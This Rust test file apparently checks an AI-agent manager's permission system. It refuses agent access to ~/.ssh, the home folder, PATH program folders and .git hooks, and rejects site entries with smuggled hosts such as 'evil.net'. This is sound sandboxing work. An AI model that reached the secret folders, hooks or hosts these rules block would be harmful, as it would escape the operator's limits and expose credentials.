use std::ffi::OsStr;
use std::fs::{self, Permissions};
use std::os::unix::ffi::OsStrExt;
use std::os::unix::fs::{MetadataExt, PermissionsExt, symlink};
use std::path::{Path, PathBuf};
use std::pin::{Pin, pin};
use std::sync::{Arc, mpsc};
use std::task::Poll;

use ai_agent_manager::access::{
    self, Access, AccessError, Checked, Folder, Folders, Internet, Repo, Site,
};
use ai_agent_manager::agents::store::AgentError;
use ai_agent_manager::api::{App, router};
use ai_agent_manager::auth::set_password;
use ai_agent_manager::chat::Chats;
use ai_agent_manager::commands::NoCommands;
use ai_agent_manager::config::Config;
use ai_agent_manager::db::Db;
use ai_agent_manager::events::{Event, Events};
use ai_agent_manager::tools::Queues;
use axum::response::IntoResponse;
use reqwest::header::{COOKIE, SET_COOKIE};
use reqwest::{Client, Method, StatusCode};
use serde_json::{Value, json};
use tempfile::TempDir;
use tokio::task::{JoinHandle, spawn_blocking};

const PASSWORD: &str = "correct horse";

/// The router on a random port, logged in, with everything in a temporary folder.
struct Server {
    app: App,
    url: String,
    client: Client,
    cookie: String,
    task: JoinHandle<()>,
    tmp: TempDir,
}

/// Everything of the app is below the home folder, in folders without a dot.
fn config(tmp: &TempDir) -> Config {
    let home = tmp.path().canonicalize().unwrap().join("home");
    Config {
        data_dir: home.join("Manager/data"),
        agents_dir: home.join("Claude/agents"),
        runtime_dir: home.join("Runtime/agent-manager"),
        claude_bin: home.join("Programs/claude"),
        self_bin: home.join("Tools/ai-agent-manager"),
        tpm: PathBuf::new(),
        obscura_bin: None,
        stealth: false,
        home_link: None,
        path_dirs: Vec::new(),
        home_dir: home,
        port: 0,
        allowed_hosts: Vec::new(),
    }
}

/// A home folder as somebody has it, with the programs of `config`.
fn home() -> TempDir {
    let tmp = TempDir::new().unwrap();
    let home = tmp.path().join("home");
    for folder in [
        ".local/bin",
        ".ssh",
        "Documents",
        "Manager/data",
        "Programs",
        "Projects/shop/web",
        "Runtime",
        "Tools",
        "Versions/7",
    ] {
        fs::create_dir_all(home.join(folder)).unwrap();
    }
    fs::write(home.join("Tools/ai-agent-manager"), "").unwrap();
    fs::write(home.join("Versions/7/claude"), "").unwrap();
    symlink(home.join("Versions/7/claude"), home.join("Programs/claude")).unwrap();
    tmp
}

async fn start() -> Server {
    start_in(home()).await
}

async fn start_in(tmp: TempDir) -> Server {
    start_with(config(&tmp), tmp).await
}

async fn start_with(config: Config, tmp: TempDir) -> Server {
    start_on(config, tmp, NoCommands::default()).await
}

async fn start_on(mut config: Config, tmp: TempDir, no_commands: NoCommands) -> Server {
    let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    config.port = listener.local_addr().unwrap().port();
    let url = format!("http://127.0.0.1:{}", config.port);
    let db = Db::open(&config.data_dir.join("manager.db")).unwrap();
    set_password(&db, PASSWORD).await.unwrap();
    let app = App {
        config: Arc::new(config),
        db,
        events: Events::default(),
        chats: Chats::default(),
        queues: Queues::default(),
        no_commands,
    };
    let service = router(app.clone());
    let task = tokio::spawn(async move { axum::serve(listener, service).await.unwrap() });
    let client = Client::builder().no_proxy().build().unwrap();
    let response = client
        .post(format!("{url}/api/login"))
        .json(&json!({ "password": PASSWORD }))
        .send()
        .await
        .unwrap();
    let cookie = response.headers()[SET_COOKIE].to_str().unwrap();
    let cookie = cookie.split(';').next().unwrap().to_owned();
    Server {
        app,
        url,
        client,
        cookie,
        task,
        tmp,
    }
}

impl Server {
    async fn restart(self) -> Server {
        self.task.abort();
        start_in(self.tmp).await
    }

    async fn send(&self, method: Method, path: &str, body: Option<Value>) -> (StatusCode, Value) {
        let mut request = self
            .client
            .request(method, format!("{}{path}", self.url))
            .header(COOKIE, &self.cookie);
        if let Some(body) = body {
            request = request.json(&body);
        }
        let response = request.send().await.unwrap();
        let status = response.status();
        (status, response.json().await.unwrap_or(Value::Null))
    }

    /// Creates an agent. Without `access`, the request does not name it.
    async fn create(&self, name: &str, access: Option<Value>) -> (StatusCode, Value) {
        let mut new = json!({ "name": name, "description": "Helps", "body": "You help.\n" });
        if let Some(access) = access {
            new["access"] = access;
        }
        self.send(Method::POST, "/api/agents", Some(new)).await
    }

    async fn agent(&self, name: &str) -> String {
        let (status, agent) = self.create(name, None).await;
        assert_eq!(status, StatusCode::CREATED, "{agent}");
        agent["id"].as_str().unwrap().to_owned()
    }

    async fn access(&self, id: &str) -> Value {
        let path = format!("/api/agents/{id}/access");
        let (status, access) = self.send(Method::GET, &path, None).await;
        assert_eq!(status, StatusCode::OK, "{access}");
        access
    }

    async fn put(&self, id: &str, access: Value) -> (StatusCode, Value) {
        let path = format!("/api/agents/{id}/access");
        self.send(Method::PUT, &path, Some(access)).await
    }

    async fn allow(&self, id: &str, access: Value) -> Value {
        let (status, answer) = self.put(id, access).await;
        assert_eq!(status, StatusCode::OK, "{answer}");
        answer
    }

    /// What the button "Check folders again" sends.
    async fn look_again(&self, id: &str) -> (StatusCode, Value) {
        let path = format!("/api/agents/{id}/access/check");
        self.send(Method::POST, &path, None).await
    }

    fn home(&self, path: &str) -> PathBuf {
        self.app.config.home_dir.join(path)
    }

    /// What a command of the agent would get now, or why it would not run.
    async fn check(&self, id: &str) -> Result<Vec<Checked>, AccessError> {
        let access = access::get(&self.app, id).await.unwrap();
        check(&self.app.config, &access)
    }

    /// The repositories that the agent could not change now, by their path in the
    /// home folder.
    async fn repos(&self, id: &str) -> Vec<String> {
        let checked = self.check(id).await.unwrap();
        let repos = checked.iter().flat_map(|folder| &folder.repos);
        let repos = repos.map(|repo| repo.path.strip_prefix(self.home("")).unwrap().to_str());
        let mut repos: Vec<_> = repos.map(|repo| repo.unwrap().to_owned()).collect();
        repos.sort();
        repos
    }

    /// The message of a refusal by `check` that names this field.
    async fn refusal(&self, id: &str, field: &str) -> String {
        let error = self.check(id).await.unwrap_err();
        assert_eq!(error.field, field, "{error}");
        error.message
    }
}

/// All folders of an agent as they are now, or why one of them cannot be used.
fn check(config: &Config, access: &Access) -> Result<Vec<Checked>, AccessError> {
    let folders = access::usable_folders(config, access);
    match folders.refused.into_iter().next() {
        Some((_, error)) => Err(error),
        None => Ok(folders.usable),
    }
}

/// What a new agent called `helper` may use, with these changes.
fn with(changes: Value) -> Value {
    let mut access = json!({
        "commands": false,
        "internet": "none",
        "sites": [],
        "work_dir": "~/Agents/helper",
        "folders": [],
        "general": false,
    });
    for (field, value) in changes.as_object().unwrap() {
        access[field] = value.clone();
    }
    access
}

fn folder(path: &str) -> Value {
    json!([{ "path": path, "change": true }])
}

/// `with`, as the page gets it if nothing is wrong and the working folder has no files.
fn shown(changes: Value) -> Value {
    let mut access = with(changes);
    access["work_dir_has_files"] = json!(false);
    access["folder_problems"] = json!({});
    access
}

/// The message of an answer that refuses this field.
fn refused(answer: (StatusCode, Value), field: &str) -> String {
    let (status, body) = answer;
    assert_eq!(status, StatusCode::UNPROCESSABLE_ENTITY, "{body}");
    assert_eq!(body["code"], "invalid_access", "{body}");
    assert_eq!(body["field"], field, "{body}");
    body["message"].as_str().unwrap().to_owned()
}

fn mode(path: &Path) -> u32 {
    fs::metadata(path).unwrap().permissions().mode() & 0o777
}

#[tokio::test]
async fn a_new_agent_may_use_nothing() {
    let s = start().await;
    let nothing = shown(json!({}));

    let id = s.agent("helper").await;
    assert_eq!(s.access(&id).await, nothing);
    // Asking for it creates nothing.
    assert!(!s.home("Agents").exists());

    let (status, answer) = s.send(Method::GET, "/api/agents/none/access", None).await;
    assert_eq!(
        (status, &answer["code"]),
        (StatusCode::NOT_FOUND, &json!("not_found"))
    );
    let (status, answer) = s.put("none", with(json!({ "commands": true }))).await;
    assert_eq!(
        (status, &answer["code"]),
        (StatusCode::NOT_FOUND, &json!("not_found"))
    );
    assert!(!s.home("Agents").exists());
}

#[tokio::test]
async fn what_was_saved_is_there_after_a_restart() {
    let s = start().await;
    let id = s.agent("helper").await;
    let other = s.agent("other").await;
    let work_dir = r#"~/Projects/Año "nuevo" d'or"#;
    fs::create_dir(s.home(r#"Projects/Año "nuevo" d'or"#)).unwrap();

    // As typed, with things that do not count.
    let answer = s
        .allow(
            &id,
            with(json!({
                "commands": true,
                "internet": "sites",
                "sites": ["https://Example.com/path", "example.org:22"],
                "work_dir": format!("{work_dir}/"),
                "folders": [
                    { "path": "~/Projects//shop", "change": true },
                    { "path": s.home("Documents"), "change": false },
                ],
            })),
        )
        .await;

    let expected = json!({
        "commands": true,
        "internet": "sites",
        "sites": ["example.com", "example.org:22"],
        "work_dir": work_dir,
        "folders": [
            { "path": "~/Projects/shop", "change": true },
            { "path": "~/Documents", "change": false },
        ],
        "general": false,
        "work_dir_has_files": false,
        "folder_problems": {},
    });
    assert_eq!(answer, expected);
    let s = s.restart().await;
    assert_eq!(s.access(&id).await, expected);
    assert_eq!(s.access(&other).await["work_dir"], "~/Agents/other");

    // The next change replaces all of it.
    let changes = json!({ "internet": "public", "work_dir": work_dir });
    let expected = shown(changes.clone());
    assert_eq!(s.allow(&id, with(changes)).await, expected);
    assert_eq!(s.access(&id).await, expected);
}

#[tokio::test]
async fn the_switch_for_general_is_saved_and_off_at_first() {
    let s = start().await;
    let id = s.agent("helper").await;
    let other = s.agent("other").await;
    assert_eq!(s.access(&id).await["general"], false);

    let on = with(json!({ "general": true, "commands": true }));
    assert_eq!(s.allow(&id, on.clone()).await["general"], true);

    // It is saved for this agent alone, and a look at its folders keeps it.
    let s = s.restart().await;
    assert_eq!(s.access(&id).await["general"], true);
    assert_eq!(s.access(&other).await["general"], false);
    assert_eq!(s.look_again(&id).await.1["general"], true);
    assert_eq!(s.access(&id).await["general"], true);

    // Who does not name it does not allow it.
    let mut unnamed = on.clone();
    unnamed.as_object_mut().unwrap().remove("general");
    assert_eq!(s.allow(&id, unnamed).await["general"], false);
    assert_eq!(s.access(&id).await["general"], false);

    // It has nothing to do with commands.
    s.task.abort();
    let no_commands = NoCommands::because("There is no systemd here.");
    let s = start_on(config(&s.tmp), s.tmp, no_commands).await;
    assert_eq!(s.allow(&id, on.clone()).await["general"], true);
    let new = with(json!({ "general": true, "work_dir": "~/Agents/new" }));
    let (status, new) = s.create("new", Some(new)).await;
    assert_eq!(status, StatusCode::CREATED, "{new}");
    let new = new["id"].as_str().unwrap();
    assert_eq!(s.access(new).await["general"], true);

    let archive = format!("/api/agents/{id}/archive");
    assert_eq!(s.send(Method::POST, &archive, None).await.0, StatusCode::OK);
    let (status, answer) = s.put(&id, with(json!({ "commands": true }))).await;
    assert_eq!(
        (status, &answer["code"]),
        (StatusCode::CONFLICT, &json!("archived"))
    );
    assert_eq!(s.access(&id).await["general"], true);
}

#[tokio::test]
async fn a_change_tells_the_browser() {
    let s = start().await;
    let id = s.agent("helper").await;
    let mut events = s.app.events.subscribe();

    refused(
        s.put(&id, with(json!({ "work_dir": "~" }))).await,
        "work_dir",
    );
    s.allow(&id, with(json!({ "internet": "public" }))).await;

    let event = events.try_recv().unwrap();
    assert!(matches!(event, Event::AgentChanged { agent_id } if agent_id == id));
    assert!(events.try_recv().is_err());
}

#[tokio::test]
async fn the_working_folder_is_made_when_commands_are_turned_on() {
    let s = start().await;
    let id = s.agent("helper").await;
    let wanted = |commands| with(json!({ "commands": commands, "work_dir": "~/Agents/a/b" }));

    let answer = s.allow(&id, wanted(false)).await;
    assert_eq!(answer["work_dir_has_files"], false);
    assert!(!s.home("Agents").exists());

    s.allow(&id, wanted(true)).await;
    for made in ["Agents", "Agents/a", "Agents/a/b"] {
        assert_eq!(mode(&s.home(made)), 0o700, "{made}");
    }

    // One that is there stays as it is.
    let shop = s.home("Projects/shop");
    fs::set_permissions(&shop, fs::Permissions::from_mode(0o755)).unwrap();
    fs::write(shop.join("prices.csv"), "1,2").unwrap();
    let wanted = with(json!({ "commands": true, "work_dir": "~/Projects/shop" }));
    let answer = s.allow(&id, wanted).await;
    assert_eq!(answer["work_dir_has_files"], true);
    assert_eq!(s.access(&id).await["work_dir_has_files"], true);
    assert_eq!(mode(&shop), 0o755);
    assert_eq!(fs::read_to_string(shop.join("prices.csv")).unwrap(), "1,2");
    // Nor does anything happen to the one before.
    assert!(s.home("Agents/a/b").exists());
}

#[tokio::test]
async fn a_folder_that_cannot_be_used_is_refused() {
    let s = start().await;
    let id = s.agent("helper").await;
    fs::write(s.home("Documents/list.txt"), "").unwrap();
    symlink(s.home("Nowhere"), s.home("Dead")).unwrap();
    symlink("Projects", s.home("Work")).unwrap();
    symlink("elsewhere", s.home("Projects/shop/web/.git")).unwrap();

    for (path, reason) in [
        ("Projects/shop", "beginning with / or ~/"),
        ("", "beginning with / or ~/"),
        ("~other/Projects", "beginning with / or ~/"),
        ("~/Projects/../Documents", "without .."),
        ("~/New/../Documents/new", "without .."),
        ("~/Projects/a\nb", "characters"),
        (
            "~/Documents/list.txt",
            "\"~/Documents/list.txt\" is not a folder.",
        ),
        ("~/Documents/list.txt/new", "is not a folder."),
        ("~/Work/shop", "It leads to \"~/Projects/shop\"."),
        ("~/Work/new", "It leads to \"~/Projects/new\"."),
        ("~/Dead/new", "It leads to \"~/Nowhere/new\"."),
        (
            "~/Projects/shop/web",
            "The link is in \"~/Projects/shop/web\".",
        ),
    ] {
        let access = with(json!({ "work_dir": path }));
        let message = refused(s.put(&id, access).await, "work_dir");
        assert!(message.contains(reason), "{path:?}: {message}");
        let access = with(json!({ "folders": folder(path) }));
        let message = refused(s.put(&id, access).await, "folders");
        assert!(message.contains(reason), "{path:?}: {message}");
    }

    // Only the working folder may be missing, and only until it is needed.
    let access = with(json!({ "commands": true, "folders": folder("~/New") }));
    let message = refused(s.put(&id, access).await, "folders");
    assert_eq!(message, "\"~/New\" does not exist.");
    assert!(!s.home("New").exists() && !s.home("Agents").exists());

    let many: Vec<_> = (0..21)
        .map(|i| json!({ "path": format!("~/Many/{i}"), "change": false }))
        .collect();
    for i in 0..21 {
        fs::create_dir_all(s.home(&format!("Many/{i}"))).unwrap();
    }
    let access = with(json!({ "folders": many }));
    let message = refused(s.put(&id, access).await, "folders");
    assert!(message.contains("20"), "{message}");
    s.allow(&id, with(json!({ "folders": many[1..] }))).await;
}

fn site(text: &str) -> String {
    let site = Site::parse(text).unwrap_or_else(|error| panic!("{text:?}: {error}"));
    serde_json::to_value(site)
        .unwrap()
        .as_str()
        .unwrap()
        .to_owned()
}

#[test]
fn sites_are_understood_as_people_type_them() {
    for (text, expected) in [
        ("example.com", "example.com"),
        ("https://Example.com/path", "example.com"),
        ("http://example.com:8080/a:b/c?d=e", "example.com:8080"),
        ("https://example.com?x=1", "example.com"),
        ("example.com#a", "example.com"),
        // Another address in the path, as an archive or a login page has it.
        (
            "web.archive.org/web/2024/https://example.com",
            "web.archive.org",
        ),
        ("example.com/login?next=https://evil.net/", "example.com"),
        ("example.com?next=https://evil.net/", "example.com"),
        ("example.com#https://evil.net/", "example.com"),
        ("https://example.com/https://evil.net/", "example.com"),
        ("example.com.", "example.com"),
        ("*.example.com", "example.com"),
        ("españa.es", "xn--espaa-rta.es"),
        ("ESPAÑA.es:443", "xn--espaa-rta.es:443"),
        ("xn--espaa-rta.es", "xn--espaa-rta.es"),
        ("example.com:22", "example.com:22"),
        (" a.b , ", "a.b"),
        (
            "r3---sn-4g5e6nz7.example.com",
            "r3---sn-4g5e6nz7.example.com",
        ),
    ] {
        assert_eq!(site(text), expected, "{text:?}");
        // What is stored is read in the same way.
        assert_eq!(site(expected), expected);
    }

    for (text, reason) in [
        ("", "Write the name of a site"),
        (" , ", "Write the name of a site"),
        ("https://", "Write the name of a site"),
        (":22", "Write the name of a site"),
        ("com", "com has no dot"),
        ("*.com", "com has no dot"),
        ("localhost", "this computer"),
        ("LOCALHOST:3000", "this computer"),
        ("app.localhost", "this computer"),
        ("192.168.1.10", "192.168.1.10 is an address"),
        ("http://192.168.1.10:8080/", "192.168.1.10 is an address"),
        ("127.1", "127.1 is an address"),
        ("0x7f.0x1", "0x7f.0x1 is an address"),
        ("１２７.0.0.1", "127.0.0.1 is an address"),
        ("::1", "::1 is an address"),
        ("[2001:db8::1]:443", "2001:db8::1 is an address"),
        ("example.com:", "from 1 to 65535"),
        ("example.com:0", "from 1 to 65535"),
        ("example.com:65536", "from 1 to 65535"),
        ("example.com:+22", "from 1 to 65535"),
        ("example.com:ssh", "from 1 to 65535"),
        ("exam ple.com", "exam ple.com is not the name of a site"),
        (
            "https://my_shop.example.com/",
            "my_shop.example.com is not the name of a site. Between the dots, a name has only \
             letters, digits and hyphens. Write it like example.com.",
        ),
        ("a.com, b.com", "a.com, b.com is not the name of a site"),
        ("me@example.com", "me@example.com is not the name of a site"),
        (
            "example..com",
            "example..com is not the name of a site. Write it like example.com.",
        ),
        ("example.com\0.evil.net", "is not the name of a site"),
    ] {
        let error = Site::parse(text).unwrap_err();
        assert_eq!(error.field, "sites");
        assert!(error.message.contains(reason), "{text:?}: {error}");
    }
}

#[tokio::test]
async fn a_list_of_sites_has_from_one_to_100() {
    let s = start().await;
    let id = s.agent("helper").await;
    let sites = |internet: &str, count: usize| {
        let sites: Vec<_> = (0..count).map(|i| format!("s{i}.example.com")).collect();
        with(json!({ "internet": internet, "sites": sites }))
    };

    let message = refused(s.put(&id, sites("sites", 0)).await, "sites");
    assert!(message.contains("at least one site"), "{message}");
    let message = refused(s.put(&id, sites("sites", 101)).await, "sites");
    assert!(message.contains("100"), "{message}");
    let access = with(json!({ "sites": ["example.com", "192.168.1.10"] }));
    let message = refused(s.put(&id, access).await, "sites");
    assert!(message.contains("192.168.1.10"), "{message}");

    s.allow(&id, sites("sites", 100)).await;
    // Kept for when the operator chooses the list again.
    let answer = s.allow(&id, sites("none", 2)).await;
    assert_eq!(answer["sites"], json!(["s0.example.com", "s1.example.com"]));

    let (status, answer) = s.put(&id, with(json!({ "internet": "all" }))).await;
    assert_eq!(
        (status, &answer["code"]),
        (StatusCode::UNPROCESSABLE_ENTITY, &json!("invalid_access"))
    );
}

#[test]
fn a_site_covers_what_is_below_it() {
    let site = Site::parse("example.com").unwrap();
    for host in [
        "example.com",
        "www.example.com",
        "a.b.example.com",
        "WWW.Example.com",
    ] {
        assert!(site.covers(host, 443) && site.covers(host, 80), "{host}");
        for port in [8080, 22, 25, 0] {
            assert!(!site.covers(host, port), "{host}:{port}");
        }
    }
    for host in [
        "badexample.com",
        "example.com.evil.net",
        "com",
        "example.org",
        "",
    ] {
        assert!(!site.covers(host, 443), "{host}");
    }

    let site = Site::parse("example.com:22").unwrap();
    assert!(site.covers("example.com", 22) && site.covers("git.example.com", 22));
    assert!(!site.covers("example.com", 443) && !site.covers("example.com", 80));
}

#[test]
fn the_internet_of_an_agent_decides_what_it_reaches() {
    let sites = ["example.com", "example.com:22"].map(|site| Site::parse(site).unwrap());
    let with = |internet| Access {
        commands: true,
        internet,
        sites: sites.to_vec(),
        work_dir: PathBuf::new(),
        folders: Vec::new(),
        general: false,
        repos: Default::default(),
    };
    for (host, port, by_sites) in [
        ("example.com", 22, true),
        ("git.example.com", 443, true),
        ("example.com", 2222, false),
        ("example.org", 22, false),
        // A site cannot be an address.
        ("203.0.113.7", 22, false),
        ("2001:db8::1", 22, false),
    ] {
        let reached = [Internet::None, Internet::Sites, Internet::Public]
            .map(|internet| with(internet).reaches(host, port));
        assert_eq!(reached, [false, by_sites, true], "{host}:{port}");
    }
}

#[tokio::test]
async fn folders_that_hold_secrets_are_refused() {
    let s = start().await;
    let id = s.agent("helper").await;
    symlink(s.home(".ssh"), s.home("Keys")).unwrap();
    for made in ["Claude/agents", "Runtime/agent-manager/run"] {
        fs::create_dir_all(s.home(made)).unwrap();
    }
    let above = s.home("..").canonicalize().unwrap();
    let above = above.to_str().unwrap();

    let mut refusals = Vec::new();
    for (path, reason) in [
        ("~", "your home folder"),
        ("~/", "your home folder"),
        (above, "your home folder"),
        ("/", "your home folder"),
        ("~/.ssh", "begins with a dot"),
        ("~/.ssh/new", "begins with a dot"),
        ("~/.local/bin", "begins with a dot"),
        ("~/.new", "begins with a dot"),
        ("~/Manager/data", "the data of this app"),
        ("~/Manager/data/new", "the data of this app"),
        ("~/Manager", "the data of this app"),
        ("~/Claude/agents", "the files of the agents"),
        ("~/Claude", "the files of the agents"),
        ("~/Runtime/agent-manager/run", "the connections of this app"),
        ("~/Runtime", "the connections of this app"),
        ("~/Tools", "the program of this app"),
        // The link that starts Claude Code, and what it leads to.
        ("~/Programs", "the program of Claude Code"),
        ("~/Versions/7", "the program of Claude Code"),
        ("~/Versions", "the program of Claude Code"),
        ("/home", "belongs to the system"),
        ("/etc", "belongs to the system"),
        ("/usr/bin", "belongs to the system"),
        ("/var/new", "belongs to the system"),
        ("/run/user/new", "belongs to the system"),
        ("~/Keys", "It leads to \"~/.ssh\"."),
    ] {
        for field in ["work_dir", "folders"] {
            let value = match field {
                "work_dir" => json!(path),
                _ => folder(path),
            };
            let access = with(json!({ "commands": true, field: value }));
            let message = refused(s.put(&id, access).await, field);
            if !message.contains(reason) {
                refusals.push(format!("{path}: {message}"));
            }
        }
    }

    assert!(refusals.is_empty(), "{refusals:#?}");
    for made in [".ssh/new", ".new", "Manager/data/new", "Agents"] {
        assert!(!s.home(made).exists(), "{made}");
    }
    let nothing = shown(json!({}));
    assert_eq!(s.access(&id).await, nothing);

    // Next to them, or on another disk.
    fs::create_dir_all(s.home("Projects/.hidden")).unwrap();
    for path in [
        "~/Projects/.hidden",
        "~/Manager/other",
        "/run/media/disk/new",
    ] {
        s.allow(&id, with(json!({ "work_dir": path }))).await;
    }
}

/// What the app says about a folder from which programs are started, or from one in it.
fn programs_from(path: &str, inside: Option<&str>, help: &str) -> String {
    let reason = format!("\"{path}\" cannot be changed by an agent, because programs are started");
    match inside {
        None => format!("{reason} from it by their name. {help}"),
        Some(inside) => format!(
            "{reason} from a folder in it by their name. {help} The programs are started from \"{inside}\"."
        ),
    }
}

/// Programs are started from these folders by their name: those of the PATH, and
/// `~/bin`, which many systems add to it at the login of the operator.
#[tokio::test]
async fn folders_from_which_programs_are_started_cannot_be_changed() {
    let tmp = home();
    let mut config = config(&tmp);
    let home = config.home_dir.clone();
    fs::create_dir_all(home.join("Scripts/bin")).unwrap();
    // Neither its end nor that of `~/Later/bin` exists yet.
    symlink("Projects/shop", home.join("Linked")).unwrap();
    config.path_dirs = ["Scripts/bin", "Later/bin", "Linked/tools"]
        .map(|dir| home.join(dir))
        .to_vec();
    let s = start_with(config, tmp).await;
    let id = s.agent("helper").await;

    for (path, inside) in [
        ("~/bin", None),
        ("~/Scripts/bin", None),
        ("~/Scripts", Some("~/Scripts/bin")),
        ("~/Later/bin", None),
        ("~/Later", Some("~/Later/bin")),
        ("~/Projects/shop/tools", None),
        ("~/Projects/shop", Some("~/Projects/shop/tools")),
        ("~/Projects", Some("~/Projects/shop/tools")),
    ] {
        let reason = |help| programs_from(path, inside, help);
        for commands in [true, false] {
            let access = with(json!({ "commands": commands, "work_dir": path }));
            let message = refused(s.put(&id, access).await, "work_dir");
            assert_eq!(message, reason("Choose another folder."));
            let access = with(json!({ "commands": commands, "folders": folder(path) }));
            let message = refused(s.put(&id, access).await, "folders");
            let help = "Give it only with Read, or choose another folder.";
            assert_eq!(message, reason(help));
        }
    }
    for made in ["bin", "Later", "Projects/shop/tools", "Agents"] {
        assert!(!s.home(made).exists(), "{made}");
    }

    // To read them does no harm, nor does a folder next to them.
    for made in ["bin", "Later/bin", "Projects/shop/tools", "Scripts/other"] {
        fs::create_dir_all(s.home(made)).unwrap();
    }
    for path in ["~/bin", "~/Scripts", "~/Later/bin", "~/Projects"] {
        let folders = json!([{ "path": path, "change": false }]);
        let access = with(json!({ "commands": true, "folders": folders }));
        s.allow(&id, access).await;
        let checked = s.check(&id).await.unwrap();
        assert_eq!(checked.len(), 2, "{path}");
    }
    let access = with(json!({ "commands": true, "work_dir": "~/Scripts/other" }));
    s.allow(&id, access).await;
    s.check(&id).await.unwrap();
}

/// The operator may start it, too, and all agents use it.
#[tokio::test]
async fn the_folder_of_obscura_cannot_be_changed() {
    let tmp = home();
    let mut config = config(&tmp);
    let downloads = config.home_dir.join("Downloads");
    // It is not there yet, so an agent could put its own one there.
    config.obscura_bin = Some(downloads.join("tools/obscura"));
    let s = start_with(config, tmp).await;
    let id = s.agent("helper").await;
    fs::create_dir_all(downloads.join("other")).unwrap();

    for path in ["~/Downloads", "~/Downloads/tools"] {
        let reason = obscura_from(path);
        let access = with(json!({ "commands": true, "work_dir": path }));
        let message = refused(s.put(&id, access).await, "work_dir");
        assert_eq!(message, format!("{reason} Choose another folder."));
        let access = with(json!({ "commands": true, "folders": folder(path) }));
        let message = refused(s.put(&id, access).await, "folders");
        let help = "Give it only with Read, or choose another folder.";
        assert_eq!(message, format!("{reason} {help}"));
    }
    // To read it does no harm, nor does a folder next to it.
    for (path, change) in [("~/Downloads", false), ("~/Downloads/other", true)] {
        let folders = json!([{ "path": path, "change": change }]);
        s.allow(&id, with(json!({ "commands": true, "folders": folders })))
            .await;
    }
}

fn obscura_from(path: &str) -> String {
    format!("\"{path}\" cannot be changed by an agent, because this app starts Obscura from it.")
}

/// Who can change a link on the way decides what is started, also if it leads nowhere now.
#[tokio::test]
async fn no_link_to_obscura_can_be_changed() {
    let tmp = home();
    let config = config(&tmp);
    let home = config.home_dir.clone();
    let version = home.join("Apps/obscura-0.3");
    let program = version.join("obscura");
    for folder in [&version, &home.join("Links"), &home.join(".local/bin")] {
        fs::create_dir_all(folder).unwrap();
    }
    fs::write(&program, "").unwrap();
    fs::set_permissions(&program, Permissions::from_mode(0o755)).unwrap();
    symlink(&version, home.join("Links/current")).unwrap();
    let usual = home.join(".local/bin/obscura");
    symlink(home.join("Links/current/obscura"), usual).unwrap();
    assert_eq!(config.obscura(), Some(program));
    let s = start_with(config, tmp).await;
    let id = s.agent("helper").await;

    for is_there in [true, false] {
        if !is_there {
            fs::rename(&version, home.join("elsewhere")).unwrap();
        }
        for path in ["~/Apps", "~/Links"] {
            let access = with(json!({ "commands": true, "folders": folder(path) }));
            let message = refused(s.put(&id, access).await, "folders");
            let reason = obscura_from(path);
            assert!(message.starts_with(&reason), "{is_there}: {message}");
        }
    }
}

/// The operator gave it before the app refused it, or it came to the PATH later.
#[tokio::test]
async fn a_folder_of_the_path_that_was_given_before_is_left_out() {
    let s = start().await;
    for folder in ["Scripts/bin", "Tools-2"] {
        fs::create_dir_all(s.home(folder)).unwrap();
    }
    let id = s.agent("helper").await;
    let access = |commands| {
        let folders = ["~/Scripts", "~/Documents"];
        let folders = folders.map(|path| json!({ "path": path, "change": true }));
        with(json!({ "commands": commands, "folders": folders }))
    };
    s.allow(&id, access(true)).await;
    assert_eq!(s.check(&id).await.unwrap().len(), 3);
    let other = s.agent("other").await;
    let works_there = |commands| with(json!({ "commands": commands, "work_dir": "~/Tools-2" }));
    s.allow(&other, works_there(false)).await;

    let mut config = config(&s.tmp);
    config.path_dirs = vec![s.home("Scripts/bin"), s.home("Tools-2")];
    s.task.abort();
    let s = start_with(config, s.tmp).await;

    let help = "Give it only with Read, or choose another folder.";
    let reason = programs_from("~/Scripts", Some("~/Scripts/bin"), help);
    // It does not keep the operator from changing something else.
    for commands in [true, false, true] {
        let saved = s.allow(&id, access(commands)).await;
        let problems = match commands {
            true => json!({ "~/Scripts": reason }),
            false => json!({}),
        };
        assert_eq!(saved["folder_problems"], problems);
        let stored = access::get(&s.app, &id).await.unwrap();
        let folders = access::usable_folders(&s.app.config, &stored);
        if !commands {
            assert_eq!(folders, Folders::default());
            continue;
        }
        let usable: Vec<_> = folders.usable.iter().map(|folder| &folder.path).collect();
        assert_eq!(usable, [&s.home("Agents/helper"), &s.home("Documents")]);
        let [(path, error)] = &folders.refused[..] else {
            panic!("{folders:?}");
        };
        assert_eq!((path, error.field), (&s.home("Scripts"), "folders"));
        assert_eq!(error.message, reason);
    }
    // The button says what is wrong.
    assert_eq!(refused(s.look_again(&id).await, "folders"), reason);
    // With Read, the agent has it again.
    let mut less = access(true);
    less["folders"][0]["change"] = json!(false);
    s.allow(&id, less).await;
    assert_eq!(s.check(&id).await.unwrap().len(), 3);

    fs::remove_dir(s.home("Tools-2")).unwrap();
    s.allow(&other, works_there(true)).await;
    let message = s.refusal(&other, "work_dir").await;
    let reason = programs_from("~/Tools-2", None, "Choose another folder.");
    assert_eq!(message, reason);
    // Nor is it made for an agent that cannot use it.
    assert!(!s.home("Tools-2").exists());
    s.allow(&other, works_there(false)).await;
}

#[tokio::test]
async fn the_git_folder_of_a_repository_cannot_be_given() {
    let s = start().await;
    let id = s.agent("helper").await;
    fs::create_dir_all(s.home("Projects/shop/.git/hooks")).unwrap();
    // As a disk that ignores the case would find it.
    fs::create_dir_all(s.home("Projects/shop/web/.Git")).unwrap();

    for path in [
        "~/Projects/shop/.git",
        "~/Projects/shop/.git/hooks",
        "~/Projects/shop/web/.Git",
        // It does not exist yet.
        "~/Projects/new/.GIT/hooks",
    ] {
        let mut answers = Vec::new();
        let access = with(json!({ "commands": true, "work_dir": path }));
        answers.push((s.put(&id, access).await, "work_dir"));
        for change in [true, false] {
            let folders = json!([{ "path": path, "change": change }]);
            let access = with(json!({ "folders": folders }));
            answers.push((s.put(&id, access).await, "folders"));
        }
        for (answer, field) in answers {
            let message = refused(answer, field);
            assert!(message.contains("but not its .git"), "{path}: {message}");
        }
    }
    assert!(!s.home("Projects/new").exists());

    // The repository itself, and names that only look similar.
    for name in ["Projects/shop.git", "Projects/.github"] {
        fs::create_dir(s.home(name)).unwrap();
    }
    let access = with(json!({
        "commands": true,
        "work_dir": "~/Projects/shop",
        "folders": [
            { "path": "~/Projects/shop.git", "change": true },
            { "path": "~/Projects/.github", "change": false },
        ],
    }));
    s.allow(&id, access).await;
}

#[tokio::test]
async fn folders_may_not_overlap() {
    let s = start().await;
    let id = s.agent("helper").await;
